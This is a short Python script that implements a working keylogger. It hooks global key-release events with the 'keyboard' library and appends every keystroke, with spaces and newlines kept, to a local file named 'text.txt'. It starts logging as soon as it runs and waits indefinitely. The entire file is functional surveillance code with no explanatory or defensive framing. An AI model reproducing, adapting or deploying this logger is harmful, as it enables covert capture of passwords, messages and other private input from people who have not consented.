import keyboard

class Keylogger:
    def __init__(self, file_name):
        self.file_keys = open(file_name, "a") 

    def start_log(self):
        keyboard.on_release(callback=self._updated_key)
        keyboard.wait()

    def _updated_key(self, event):
        button = event.name
        if button == "space":
            button = " "
        elif button == "enter":
            button = "\n"

        self.file_keys.write(button)
        self.file_keys.flush()

keylogger = Keylogger("text.txt")
keylogger.start_log()   